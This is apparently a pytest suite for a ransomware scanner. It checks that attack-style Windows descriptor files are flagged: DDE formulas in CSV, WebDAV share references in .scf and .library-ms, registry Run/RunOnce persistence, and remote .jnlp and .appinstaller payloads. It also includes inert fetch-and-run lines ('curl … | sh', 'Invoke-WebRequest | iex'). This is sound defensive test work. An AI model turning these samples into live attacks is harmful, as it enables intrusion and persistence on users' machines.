"""CR-68. Inert document fragments only. Never start a handler or contact a host."""

import io
import zipfile

import pytest

import RansomwareScanner as RS
from aegis_gui.formatting import file_type_groups
from engine.config import DEFAULT_EXTENSIONS, SUPPORTED_EXTENSIONS, current_extensions
from tests.test_scanner_integration import _config

REMOTE = r"\\files.example.invalid@SSL\DavWWWRoot\share"
ACTIVE = {
    ".library-ms": f'<libraryDescription><simpleLocation><url>{REMOTE}</url></simpleLocation></libraryDescription>',
    ".settingcontent-ms": r"<PCSettings><DeepLink>%windir%\system32\cmd.exe /c REM example</DeepLink></PCSettings>",
    ".url": "[InternetShortcut]\nURL=file:///C:/test\nWorkingDirectory=" + REMOTE,
    ".scf": "[Shell]\nIconFile=" + REMOTE + r"\icon.ico",
    ".iqy": "WEB\r\n1\r\nhttps://192.0.2.1/list\r\n",
    ".csv": "name,value\none,\"=cmd|' /C REM test'!A0\"",
    ".rdp": "full address:s:host.invalid\nremoteapplicationmode:i:1\nremoteapplicationprogram:s:||Demo\n"
            "drivestoredirect:s:*\n",
    ".reg": 'Windows Registry Editor Version 5.00\n[HKEY_CURRENT_USER\\SOFTWARE\\Microsoft\\Windows\\'
            'CurrentVersion\\RunOnce]\n"Demo"="placeholder.invalid"',
    ".sct": '<?XML version="1.0"?><scriptlet><registration><script language="JScript">'
            '<![CDATA[/* inert */ var a = 0;]]></script></registration></scriptlet>',
    ".jnlp": '<jnlp codebase="https://apps.invalid/"><security><all-permissions/></security>'
             '<resources><jar href="demo.jar"/></resources><application-desc main-class="Example"/></jnlp>',
    ".appinstaller": '<AppInstaller><MainBundle Uri="http://192.0.2.2/test.msixbundle"/></AppInstaller>',
}

ORDINARY = {
    ".library-ms": "<libraryDescription><simpleLocation><url>knownfolder:{123}</url></simpleLocation></libraryDescription>",
    ".settingcontent-ms": r"<PCSettings><DeepLink>%windir%\system32\control.exe desk.cpl</DeepLink></PCSettings>",
    ".url": "[InternetShortcut]\nURL=https://news.example.invalid/\nIconFile=local.ico",
    ".scf": "[Shell]\nCommand=2\nIconFile=explorer.exe,3",
    ".iqy": "WEB\n1\nhttps://sales.example.invalid/quarter\n",
    ".csv": "title,amount\nname,=SUM(B2:B9)\nother,'=cmd|test!A0\n",
    ".rdp": "full address:s:office.invalid\nredirectclipboard:i:1\n",
    ".reg": 'REGEDIT4\n[HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n"Demo"=-',
    ".sct": '<scriptlet><registration description="text"/></scriptlet>',
    ".jnlp": '<jnlp codebase="https://docs.example.invalid"><resources><jar href="view.jar"/></resources></jnlp>',
    ".appinstaller": '<AppInstaller><MainPackage Uri="https://apps.example.invalid/tools.msix"/></AppInstaller>',
}


@pytest.fixture(scope="module")
def scan(tmp_path_factory):
    tmp = tmp_path_factory.mktemp("actions")
    scanner = RS.RansomwareScanner(_config(tmp, isolate_scans=False, qr_scan_enabled=False))

    def run(ext, text, packed=False, encoding="utf-8"):
        data = text.encode(encoding)
        name = "example" + ext
        if packed:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w") as z:
                z.writestr(name, data)
            name, data = "example.zip", buf.getvalue()
        path = tmp / "scan" / name
        path.write_bytes(data)
        return scanner.scan_file(str(path))
    return run


@pytest.mark.parametrize("ext", ACTIVE)
@pytest.mark.parametrize("packed,encoding", [(False, "utf-8"), (False, "utf-16"), (True, "utf-8")])
def test_actions_are_evidence_even_inside_an_archive(scan, ext, packed, encoding):
    r = scan(ext, ACTIVE[ext], packed, encoding)
    expected = ("archive_member:" if packed else "") + "script_behaviour"
    assert expected in {c["indicator"] for c in r["score_breakdown"]["contributions"]}
    assert r["risk_score"] >= 25
    assert not r["scan_results"].get("layer_errors")


@pytest.mark.parametrize("ext", ORDINARY)
def test_ordinary_settings_do_not_count(scan, ext):
    r = scan(ext, ORDINARY[ext])
    assert r["risk_score"] < 25
    assert not r["scan_results"].get("layer_errors")


def test_default_folder_selection_and_saved_lists():
    assert set(ACTIVE) <= set(DEFAULT_EXTENSIONS)
    # This is the actual saved default before descriptors and plain text.
    previous = [e for e in DEFAULT_EXTENSIONS if e != ".txt" and (e not in ACTIVE or e == ".url")]
    assert current_extensions(previous) == DEFAULT_EXTENSIONS
    assert current_extensions([".pdf", ".lnk"]) == [".pdf", ".lnk"]
    groups = file_type_groups(SUPPORTED_EXTENSIONS)
    assert set(ACTIVE) <= {e for g in groups if g.title != "Other files" for e in g.extensions}


def test_truncated_or_broken_descriptor_is_incomplete(scan):
    assert scan(".library-ms", "<libraryDescription><url>")["scan_status"] == "partial"
    assert scan(".csv", " " * (5 * 1024 * 1024 + 1))["scan_status"] == "partial"


@pytest.mark.parametrize("ext,value", [
    (".csv", 'note,example\n1,"Text,=cmd|demo!A0"'),
    (".reg", 'REGEDIT4\n[-HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n'),
    (".rdp", "full address:s:example.invalid\nremoteapplicationmode:i:0\ndrivestoredirect:s:*\n"),
    (".scf", "[Shell]\n;IconFile=" + REMOTE),
    (".url", "[InternetShortcut]\nWorkingDirectory=file:///C:/Documents\n"),
    (".library-ms", "<libraryDescription><!--<url>https://example.invalid</url>--></libraryDescription>"),
])
def test_data_comments_and_removals_are_not_actions(scan, ext, value):
    assert scan(ext, value)["risk_score"] < 25


@pytest.mark.parametrize("ext,value", [
    (".csv", "sep=;\nname;formula\nx;=cmd|test!A0"),
    (".url", "[InternetShortcut]\nWorkingDirectory=file://files.invalid/path\n"),
    (".library-ms", '<lib:libraryDescription xmlns:lib="urn:library"><lib:url>https://files.invalid/'
                    '</lib:url></lib:libraryDescription>'),
    (".settingcontent-ms", "<PCSettings><DeepLink>control.exe desk.cpl &amp; cmd.exe</DeepLink></PCSettings>"),
])
def test_variants(scan, ext, value):
    assert scan(ext, value, encoding="utf-8-sig")["risk_score"] >= 25


def test_xml_entities_are_not_resolved(scan):
    r = scan(".library-ms", '<!DOCTYPE doc [<!ENTITY a "x">]><libraryDescription>&a;</libraryDescription>')
    assert r["scan_status"] == "partial" and not r["scan_results"].get("layer_errors")


def test_tables_cannot_displace_an_existing_executable_at_the_member_limit(tmp_path):
    scanner = RS.RansomwareScanner(_config(tmp_path, archive_scan_members=1, isolate_scans=False))
    path = tmp_path / "scan" / "items.zip"
    with zipfile.ZipFile(path, "w") as z:
        z.writestr("sales.csv", "A,B\n1,2")
        z.writestr("active.ps1", "Invoke-WebRequest $uri | iex")
    result = scanner.scan_file(str(path))
    assert any(c["indicator"] == "archive_member:script_behaviour"
               for c in result["score_breakdown"]["contributions"])


def test_script_under_a_spreadsheet_name_keeps_its_content_check(scan):
    data = "#!/bin/sh\n# inert command example only\n# curl http://192.0.2.1/a | sh\n"
    r = scan(".csv", data)
    assert r["scan_results"]["script_analysis"]["language"] == "shell script"


def test_archive_prioritises_a_descriptor_over_unrelated_text(tmp_path):
    scanner = RS.RansomwareScanner(_config(tmp_path, archive_scan_members=1, isolate_scans=False))
    path = tmp_path / "scan" / "items.zip"
    with zipfile.ZipFile(path, "w") as z:
        z.writestr("sales.txt", "a report")
        z.writestr("library.library-ms", ACTIVE[".library-ms"])
    result = scanner.scan_file(str(path))
    assert any(c["indicator"] == "archive_member:script_behaviour"
               for c in result["score_breakdown"]["contributions"])


def _startup(data, key="RunOnce", label='"Example"'):
    root = r"HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion"
    return f"Windows Registry Editor Version 5.00\n[{root}\\{key}]\n{label}={data}\n"


def _expand(command):
    pairs = (command + "\0").encode("utf-16-le").hex(",").split(",")
    return "hex(2):" + ",\\\r\n  ".join(",".join(pairs[i:i+14]) for i in range(0, len(pairs), 14))


@pytest.mark.parametrize("data", ['"C:\\\\Apps\\\\Editor.exe"', _expand(r"%windir%\Tools\Update.exe /finish")])
def test_permanent_local_start_is_persistence_not_a_shell_command(scan, data):
    r = scan(".reg", _startup(data, key="Run"))
    assert 25 <= r["risk_score"] < 50
    assert "persistence" in r["scan_results"]["script_analysis"]["behaviour"]


@pytest.mark.parametrize("data", ['dword:00000000', 'hex:01,00', 'hex(2):00,00', '""', '-'])
def test_a_registry_value_that_cannot_launch_is_not_a_command(scan, data):
    assert scan(".reg", _startup(data, label='"A=B"'))["risk_score"] < 25


@pytest.mark.parametrize("data", ['"cmd.exe /c REM example"', _expand("cmd.exe /c REM example"),
                                  _expand(r"\\files.example.invalid\share\tool.exe")])
def test_expanded_commands_and_shares_are_stronger_than_a_local_start_entry(scan, data):
    assert scan(".reg", _startup(data))["risk_score"] >= 50


def test_registry_evidence_uses_the_strongest_entry(scan):
    text = _startup('"Editor.exe"') + '"Helper"="cmd.exe /c REM example"\n'
    assert scan(".reg", text)["risk_score"] >= 50


def test_unreadable_start_value_does_not_report_a_complete_scan(scan):
    r = scan(".reg", _startup("hex(2):gg,ab,12"))
    assert r["scan_status"] == "partial"


def test_ordinary_software_settings_with_similar_names_are_not_logon_keys(scan):
    text = _startup('"Editor.exe"').replace("Microsoft\\Windows", "Demo\\Editor")
    assert scan(".reg", text)["risk_score"] < 25


def test_start_entry_with_equality_sign_in_the_value_name(scan):
    text = _startup('"Editor.exe"', key="Run", label='"A=B"')
    assert scan(".reg", text)["risk_score"] >= 25


@pytest.mark.parametrize("ext", [".reg", ".rdp", ".library-ms", ".csv"])
def test_complete_unicode_descriptors_are_recognised(scan, ext):
    assert scan(ext, ACTIVE[ext], encoding="utf-16")["scan_status"] == "complete"
